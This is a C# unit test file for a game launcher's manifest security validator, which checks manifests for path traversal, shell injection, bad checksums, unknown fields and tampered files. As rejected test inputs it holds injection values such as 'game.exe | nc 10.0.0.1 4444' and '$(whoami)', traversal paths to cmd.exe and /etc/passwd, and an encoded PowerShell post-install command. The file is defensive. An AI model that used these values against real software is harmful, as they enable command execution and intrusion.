using System.Security.Cryptography;
using System.Text;
using Runtime.Abstractions.Models;
using Runtime.Abstractions.Validation;

namespace GameLauncher.Tests;

public sealed class ManifestSecurityValidatorTests
{
    private const string SampleValidSha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855";

    [Fact]
    public void ParseAndValidateJson_WithValidMultiTargetManifest_ReturnsValid()
    {
        var json = $$"""
            {
              "manifestVersion": 1,
              "gameId": "nebula-vanguard",
              "name": "Nebula Vanguard",
              "version": "1.2.0",
              "developer": "Studio Nova",
              "description": "Arcade space shooter.",
              "minLauncherVersion": "1.0.0",
              "saveDataRelativePath": "saves/profile",
              "targets": [
                {
                  "platform": "web",
                  "architecture": "any",
                  "runtime": "html5",
                  "entryPoint": "index.html",
                  "archiveSha256": "{{SampleValidSha256}}",
                  "archiveSizeBytes": 4096,
                  "files": [
                    {
                      "relativePath": "index.html",
                      "sizeBytes": 1024,
                      "sha256": "{{SampleValidSha256}}"
                    }
                  ]
                },
                {
                  "platform": "windows",
                  "architecture": "x64",
                  "runtime": "dotnet",
                  "entryPoint": "bin/NebulaVanguard.exe",
                  "arguments": ["--fullscreen", "--lang=fr"],
                  "archiveSha256": "{{SampleValidSha256}}",
                  "archiveSizeBytes": 81920
                }
              ]
            }
            """;

        var result = ManifestSecurityValidator.ParseAndValidateJson(json, out var manifest);

        Assert.True(result.IsValid, string.Join(" | ", result.Errors));
        Assert.NotNull(manifest);
        Assert.Equal("nebula-vanguard", manifest!.GameId);
        Assert.Equal(2, manifest.Targets.Count);
    }

    [Theory]
    [InlineData("../cmd.exe")]
    [InlineData("bin/../../Windows/System32/cmd.exe")]
    [InlineData("/etc/passwd")]
    [InlineData(@"C:\Windows\System32\calc.exe")]
    [InlineData(@"bin\game.exe")]
    public void Validate_WithPathTraversalOrAbsolutePathInEntryPoint_RejectsWithPathTraversal(string maliciousEntryPoint)
    {
        var manifest = CreateMinimalValidManifest() with
        {
            Targets =
            [
                new ManifestTarget
                {
                    Platform = "windows",
                    Architecture = "x64",
                    Runtime = "native",
                    EntryPoint = maliciousEntryPoint
                }
            ]
        };

        var result = ManifestSecurityValidator.Validate(manifest);

        Assert.False(result.IsValid);
        Assert.Equal("PATH_TRAVERSAL_DETECTED", result.ErrorCode);
    }

    [Fact]
    public void Validate_WithPathTraversalInFileRelativePath_RejectsManifest()
    {
        var manifest = CreateMinimalValidManifest() with
        {
            Targets =
            [
                new ManifestTarget
                {
                    Platform = "web",
                    Architecture = "any",
                    Runtime = "html5",
                    EntryPoint = "index.html",
                    Files =
                    [
                        new ManifestFileEntry
                        {
                            RelativePath = "assets/../../secrets.txt",
                            SizeBytes = 64,
                            Sha256 = SampleValidSha256
                        }
                    ]
                }
            ]
        };

        var result = ManifestSecurityValidator.Validate(manifest);

        Assert.False(result.IsValid);
        Assert.Equal("PATH_TRAVERSAL_DETECTED", result.ErrorCode);
    }

    [Theory]
    [InlineData("game.exe; whoami")]
    [InlineData("game.exe && calc.exe")]
    [InlineData("game.exe | nc 10.0.0.1 4444")]
    [InlineData("`id`")]
    [InlineData("$(whoami)")]
    public void Validate_WithShellInjectionInEntryPointOrArguments_RejectsWithShellInjectionCode(string payload)
    {
        var manifestBadArg = CreateMinimalValidManifest() with
        {
            Targets =
            [
                new ManifestTarget
                {
                    Platform = "windows",
                    Architecture = "x64",
                    Runtime = "native",
                    EntryPoint = "Game.exe",
                    Arguments = ["--user", payload]
                }
            ]
        };

        var argResult = ManifestSecurityValidator.Validate(manifestBadArg);
        Assert.False(argResult.IsValid);
        Assert.Equal("SHELL_INJECTION_DETECTED", argResult.ErrorCode);

        var manifestBadEntry = CreateMinimalValidManifest() with
        {
            Targets =
            [
                new ManifestTarget
                {
                    Platform = "windows",
                    Architecture = "x64",
                    Runtime = "native",
                    EntryPoint = payload
                }
            ]
        };

        var entryResult = ManifestSecurityValidator.Validate(manifestBadEntry);
        Assert.False(entryResult.IsValid);
        Assert.Equal("SHELL_INJECTION_DETECTED", entryResult.ErrorCode);
    }

    [Theory]
    [InlineData("not-a-sha256")]
    [InlineData("1234567890abcdef")]
    [InlineData("zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz")]
    public void Validate_WithInvalidSha256Checksum_RejectsWithInvalidSha256(string badSha256)
    {
        var manifest = CreateMinimalValidManifest() with
        {
            Targets =
            [
                new ManifestTarget
                {
                    Platform = "web",
                    Architecture = "any",
                    Runtime = "web",
                    EntryPoint = "index.html",
                    ArchiveSha256 = badSha256,
                    ArchiveSizeBytes = 512
                }
            ]
        };

        var result = ManifestSecurityValidator.Validate(manifest);

        Assert.False(result.IsValid);
        Assert.Equal("INVALID_SHA256", result.ErrorCode);
    }

    [Fact]
    public void ParseAndValidateJson_WithUnauthorizedRootProperty_RejectsStrictSchema()
    {
        const string json = """
            {
              "manifestVersion": 1,
              "gameId": "cybergrid-protocol",
              "name": "CyberGrid Protocol",
              "version": "1.0.0",
              "developer": "Studio Nova",
              "postInstallShellCommand": "powershell -enc AAAA",
              "targets": [
                {
                  "platform": "web",
                  "runtime": "html5",
                  "entryPoint": "index.html"
                }
              ]
            }
            """;

        var result = ManifestSecurityValidator.ParseAndValidateJson(json, out _);

        Assert.False(result.IsValid);
        Assert.Contains(result.Errors, e => e.Contains("postInstallShellCommand", StringComparison.Ordinal));
    }

    [Fact]
    public void ResolveConfinedPath_BlocksDirectoryEscapeAndResolvesValidSubpath()
    {
        var sandboxRoot = Path.Combine(Path.GetTempPath(), $"gl_test_sandbox_{Guid.NewGuid():N}");
        Directory.CreateDirectory(sandboxRoot);
        try
        {
            var resolved = ManifestSecurityValidator.ResolveConfinedPath(sandboxRoot, "bin/Game.exe");
            Assert.StartsWith(Path.GetFullPath(sandboxRoot), resolved, StringComparison.OrdinalIgnoreCase);

            Assert.Throws<InvalidOperationException>(() =>
                ManifestSecurityValidator.ResolveConfinedPath(sandboxRoot, "../outside.exe"));
        }
        finally
        {
            if (Directory.Exists(sandboxRoot))
            {
                Directory.Delete(sandboxRoot, recursive: true);
            }
        }
    }

    [Fact]
    public async Task VerifyInstalledFilesIntegrityAsync_DetectsTamperedSha256AndAcceptsAuthenticFile()
    {
        var tempDir = Path.Combine(Path.GetTempPath(), $"gl_integrity_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);
        try
        {
            var fileBytes = Encoding.UTF8.GetBytes("<html><body>Authentic Build</body></html>");
            var expectedSha = Convert.ToHexString(SHA256.HashData(fileBytes)).ToLowerInvariant();
            var indexPath = Path.Combine(tempDir, "index.html");
            await File.WriteAllBytesAsync(indexPath, fileBytes);

            var target = new ManifestTarget
            {
                Platform = "web",
                Runtime = "html5",
                EntryPoint = "index.html",
                Files =
                [
                    new ManifestFileEntry
                    {
                        RelativePath = "index.html",
                        SizeBytes = fileBytes.LongLength,
                        Sha256 = expectedSha
                    }
                ]
            };

            var okResult = await ManifestSecurityValidator.VerifyInstalledFilesIntegrityAsync(target, tempDir);
            Assert.True(okResult.IsValid);

            // Tamper same-length content to trigger SEC_HASH_MISMATCH
            var tamperedBytes = Encoding.UTF8.GetBytes("<html><body>Tampered! Build</body></html>");
            await File.WriteAllBytesAsync(indexPath, tamperedBytes);

            var failResult = await ManifestSecurityValidator.VerifyInstalledFilesIntegrityAsync(target, tempDir);
            Assert.False(failResult.IsValid);
            Assert.Equal("SEC_HASH_MISMATCH", failResult.ErrorCode);
        }
        finally
        {
            if (Directory.Exists(tempDir))
            {
                Directory.Delete(tempDir, recursive: true);
            }
        }
    }

    private static GameManifest CreateMinimalValidManifest() => new()
    {
        ManifestVersion = 1,
        GameId = "test-game",
        Name = "Test Game",
        Version = "1.0.0",
        Developer = "Test Studio",
        Targets =
        [
            new ManifestTarget
            {
                Platform = "web",
                Architecture = "any",
                Runtime = "html5",
                EntryPoint = "index.html"
            }
        ]
    };
}
